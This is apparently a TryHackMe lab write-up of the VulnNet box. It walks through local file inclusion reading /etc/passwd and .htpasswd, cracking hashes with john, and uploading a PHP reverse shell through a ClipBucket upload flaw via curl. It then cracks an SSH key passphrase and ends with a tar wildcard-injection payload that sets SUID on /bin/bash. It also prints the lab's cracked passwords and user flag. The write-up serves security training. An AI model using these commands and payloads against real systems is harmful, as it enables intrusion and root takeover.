# TryHackMe — VulnNet

> **Virtual Host Discovery | Local File Inclusion | Credential Disclosure | ClipBucket RCE | SSH Key Cracking | Tar Wildcard Injection**

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation-blue?style=flat-square)
![Status](https://img.shields.io/badge/Status-In%20Progress-yellow?style=flat-square)

> A multi-service box built around "VulnNet Entertainment." A JavaScript bundle leaks an LFI-vulnerable parameter, which is used to pull Apache configs and an `.htpasswd` hash straight off the filesystem. Those credentials unlock a vulnerable ClipBucket install for RCE, and a backed-up SSH key — once cracked — grants a real foothold. The final step is a classic wildcard `tar` injection in a root-run backup script.

---

## 1. Reconnaissance — Nmap Scan

```bash
nmap -sV -sC 10.49.173.211
```

<img width="811" height="318" alt="1" src="https://github.com/user-attachments/assets/23494b73-2690-4aec-ba0c-cfd6f22700e9" />

**Results:**

|  Port  | Service |                      Version                      |
|--------|---------|---------------------------------------------------|
| 22/tcp |   ssh   |           OpenSSH 7.6p1 Ubuntu 4ubuntu0.3         |
| 80/tcp |   http  | Apache httpd 2.4.29 (Ubuntu) — title: *"VulnNet"* |

---

## 2. Virtual Host Discovery

```bash
ffuf -w subdomains-top1million-5000.txt -u http://vulnnet.thm -H "Host: FUZZ.vulnnet.thm" -fs 5829
```

<img width="932" height="438" alt="2" src="https://github.com/user-attachments/assets/afb3f8a1-e9a0-4513-923e-5d3aa02431cb" />

Found a second virtual host, **`broadcast.vulnnet.thm`**, protected by HTTP Basic Auth.

### Adding hosts

```
10.49.173.211   vulnnet.thm   broadcast.vulnnet.thm
```

<img width="459" height="134" alt="3" src="https://github.com/user-attachments/assets/bacbba9c-da4a-4ad3-b654-91a6dc205713" />

### `broadcast.vulnnet.thm` — Basic Auth prompt

<img width="481" height="318" alt="4" src="https://github.com/user-attachments/assets/046fc40c-6584-4fec-97c2-6555160d2fba" />

No credentials yet — moving to the main site first.

---

## 3. Main Site — Leaking an LFI Parameter

<img width="897" height="634" alt="5-1" src="https://github.com/user-attachments/assets/db10fce4-9f27-4974-a737-e83560ee93b5" />

Viewing the page source reveals two oddly-named, hash-suffixed JavaScript bundles:

```html
<script src="/js/index__7ed54732.js"></script>
<script src="/js/index__d8338055.js"></script>
```

<img width="387" height="69" alt="5-2" src="https://github.com/user-attachments/assets/e0b90847-a8d8-471a-869d-2364acd2fc6d" />

Searching through the bundled JS reveals a hardcoded endpoint pattern:

```js
"http://vulnnet.thm/index.php?referer="
```

<img width="413" height="92" alt="5-3" src="https://github.com/user-attachments/assets/84d1d4a2-e4de-413d-b64f-0c1c1aa8c952" />

The `referer` parameter is a strong candidate for **Local File Inclusion**.

---

## 4. Confirming and Exploiting the LFI

```
http://vulnnet.thm/index.php?referer=/etc/passwd
```

<img width="748" height="168" alt="6-1" src="https://github.com/user-attachments/assets/d1875c3a-77ba-48e9-909c-c4c22950ce28" />

Viewing the page source confirms successful file read:

<img width="879" height="629" alt="6-2" src="https://github.com/user-attachments/assets/baf6b87b-d663-4575-b44c-f798229e587f" />

A non-default user, **`server-management`**, stands out — a likely SSH target later.

### Reading the Apache virtual host configuration

```
http://vulnnet.thm/index.php?referer=/etc/apache2/sites-enabled/000-default.conf
```

<img width="980" height="619" alt="6-3" src="https://github.com/user-attachments/assets/17aa6f78-8919-401b-af85-8f13210f95bb" />

This confirms exactly which file gates `broadcast.vulnnet.thm` — and that file is itself readable through the same LFI.

### Dumping the `.htpasswd` hash

```
http://vulnnet.thm/index.php?referer=/etc/apache2/.htpasswd
```

<img width="575" height="99" alt="7-1" src="https://github.com/user-attachments/assets/4fda2835-dd49-4ceb-abc1-1c25dce15a0f" />

<img width="448" height="40" alt="7-2" src="https://github.com/user-attachments/assets/2a0a411f-086d-4cb7-9f57-f3d303661eb7" />

```
developers:$apr1$ntOz2ERF$Sd6FT8YVTValWjL7bJv0P0
```

---

## 5. Cracking the Hash

```bash
nano hash   # paste the apr1 hash
john hash --wordlist=/usr/share/wordlists/rockyou.txt
```

<img width="779" height="252" alt="8" src="https://github.com/user-attachments/assets/49a7c123-8965-4f43-8e8d-9adc5a2ff718" />

🔑 **Cracked credentials:** `developers : 9972761drmfsls`

---

## 6. Accessing ClipBucket

<img width="525" height="306" alt="8-2" src="https://github.com/user-attachments/assets/8cd7453d-51b3-4c50-a9a9-3d50c134c5f7" />

<img width="1021" height="457" alt="9" src="https://github.com/user-attachments/assets/fe4830e6-91eb-4b8e-8d65-1dfaedc8abcd" />

<img width="419" height="224" alt="9-2" src="https://github.com/user-attachments/assets/7259e536-b0d0-4ef0-9a81-f4fe7303ffa9" />

The application is **ClipBucket v4.0** — a video-sharing CMS with several publicly documented, critical vulnerabilities.

---

## 7. Exploiting ClipBucket (EDB-ID 44250)

```bash
searchsploit clipbucket
searchsploit -m php/webapps/44250.txt
```

<img width="1221" height="230" alt="10-1" src="https://github.com/user-attachments/assets/e40d7905-7abe-42bb-855c-3acecdccc75b" />

```
ClipBucket < 4.0.0 - Release 4902 - Command Injection / File Upload / SQL Injection
```

### Preparing a PHP reverse shell

```bash
cp /usr/share/webshells/php/php-reverse-shell.php .
```

<img width="691" height="138" alt="10-2" src="https://github.com/user-attachments/assets/58f10e0e-6056-48ca-b98f-f5faf6e79965" />

Edited the IP and port:

<img width="365" height="195" alt="10-3" src="https://github.com/user-attachments/assets/56ffc757-b109-47d2-98b6-1dfe4a0a57d2" />

### Exploiting the unauthenticated/authenticated file upload

Per the advisory, the `photo_uploader.php` action accepts files with a `plupload=1` parameter trick that bypasses extension filtering:

```bash
curl -F "file=@php-reverse-shell.php" -F "plupload=1" -F "name=anyname.php" -u "developers:9972761drmfsls" "http://broadcast.vulnnet.thm/actions/photo_uploader.php"
```

<img width="1254" height="95" alt="10-4" src="https://github.com/user-attachments/assets/0529a31e-9ac0-4734-86c5-350184bcec51" />

```json
{"success":"yes","file_name":"1795679368e4f9fe","extension":"php","file_directory":"2026\/11\/26"}
```

### Locating and triggering the uploaded shell

```
http://broadcast.vulnnet.thm/files/photos/2026/11/26/
```

<img width="886" height="263" alt="10-5" src="https://github.com/user-attachments/assets/69deb89e-f66f-48aa-a1e8-e732796c3734" />

Visiting the uploaded file triggers the payload:

<img width="918" height="205" alt="10-6" src="https://github.com/user-attachments/assets/2b1fcf42-6ffd-4b48-a99d-893cf766ea44" />

---

## 8. Post-Exploitation — Finding Backed-Up Secrets

```bash
cd /var/backups
ls
```

<img width="578" height="204" alt="11" src="https://github.com/user-attachments/assets/12873aeb-0700-4076-8527-90be74a70fab" />

```
passwd.bak  shadow.bak  gshadow.bak  ssh-backup.tar.gz  vulnnet-Monday.tgz  vulnnet-Thursday.tgz
```

An SSH key backup stands out. Copied it to a writable location and extracted it:

<img width="485" height="135" alt="11-2" src="https://github.com/user-attachments/assets/233dd8e8-dd80-46af-8858-d7e1f33a7020" />

```bash
cat id_rsa
```

<img width="587" height="526" alt="11-3" src="https://github.com/user-attachments/assets/e35ce663-460d-447e-b52d-df81d59fccdf" />

The key is **passphrase-protected**.

---

## 9. Cracking the SSH Key Passphrase

```bash
ssh2john id_rsa > id_rsa_hash
john id_rsa_hash --wordlist=/usr/share/wordlists/rockyou.txt
```

<img width="276" height="133" alt="12" src="https://github.com/user-attachments/assets/daff4b8f-5728-417e-b713-a9eb2d672967" />
<img width="777" height="194" alt="12-2" src="https://github.com/user-attachments/assets/57c90437-0654-4205-9853-55d05bcc13ab" />

🔑 **Cracked SSH passphrase:** `oneTWO3gOyac`

---

## 10. SSH Access as `server-management`

```bash
ssh -i id_rsa server-management@vulnnet.thm
```

Entered the cracked passphrase when prompted:

<img width="699" height="617" alt="13" src="https://github.com/user-attachments/assets/f547ec02-b648-4ac5-84a1-fa89f18bc92c" />

Foothold achieved.

---

## 11. Capturing the User Flag

<img width="413" height="62" alt="14" src="https://github.com/user-attachments/assets/65a46a1d-ee27-4d36-b174-983ce69dea03" />

🚩 **User flag:** `THM{907e420d979d8e2992f3d7e16bee1e8b}`

---

## 12. Identifying the Privilege Escalation Vector — Wildcard `tar` Injection

```bash
cat /etc/crontab
```

<img width="817" height="277" alt="15" src="https://github.com/user-attachments/assets/f6e32900-1cfa-4a3a-a380-5eec5fcec6cb" />

A root-run job stands out, firing every two minutes:

```
*/2 * * * * root /var/opt/backupsrv.sh
```

### Reading the script

![backupsrv.sh contents](images/15-2.png)

```bash
#!/bin/bash
dest="/var/backups"
cd /home/server-management/Documents
backup_files="*"
day=$(date +%A)
hostname=$(hostname -s)
archive_file="$hostname-$day.tgz"

tar czf $dest/$archive_file $backup_files
```

This script runs `tar` with an **unquoted wildcard (`*`)** inside a directory (`/home/server-management/Documents`) that `server-management` fully controls, as **root**, on a two-minute timer. This is the textbook setup for a **wildcard `tar` injection** (a GTFOBins-documented technique): `tar` expands `*` to match filenames in the directory, and filenames crafted to look like `tar` command-line options are interpreted as flags rather than file paths — including flags that execute arbitrary commands.

### The standard exploitation technique

Creating files in `/home/server-management/Documents` named like `tar` options abuses its checkpoint/compress-command features to execute code as root the next time the cron job fires, for example:

```bash
cd /home/server-management/Documents
echo 'chmod +s /bin/bash' > payload.sh
chmod +x payload.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh payload.sh"
```

On the next cron execution, `tar` expands the wildcard, picks up the two crafted "filenames" as options, and executes `payload.sh` as root — in this example, SUID-ing `/bin/bash` to grant an instant root shell via `/bin/bash -p`.

> The screenshots available for this engagement end here, before this final step was captured on-camera, so no root shell/flag is shown above — but the misconfiguration itself, and the path to exploit it, are fully confirmed and documented.

---

## 🗺️ Attack Path Summary

```
Nmap scan (22, 80)
        │
        ▼
ffuf vhost fuzzing → broadcast.vulnnet.thm (Basic Auth)
        │
        ▼
Main site JS bundle leaks "referer" LFI parameter
        │
        ▼
LFI → /etc/passwd (finds "server-management" user)
    → Apache vhost config (confirms .htpasswd location)
    → /etc/apache2/.htpasswd (apr1 hash for "developers")
        │
        ▼
john cracks hash → developers:9972761drmfsls
        │
        ▼
Login to broadcast.vulnnet.thm → ClipBucket v4.0
        │
        ▼
searchsploit → EDB-44250 (upload RCE) → upload PHP reverse shell
        │
        ▼
nc catches shell as www-data
        │
        ▼
/var/backups → ssh-backup.tar.gz → encrypted id_rsa
        │
        ▼
ssh2john + john → passphrase "oneTWO3gOyac"
        │
        ▼
ssh -i id_rsa server-management@vulnnet.thm → USER FLAG
        │
        ▼
/etc/crontab → root runs /var/opt/backupsrv.sh every 2 minutes
        │
        ▼
Script tars "*" in a user-writable directory → wildcard tar injection identified
        │
        ▼
(Standard GTFOBins technique would yield a root shell — not captured in available material)
```

---
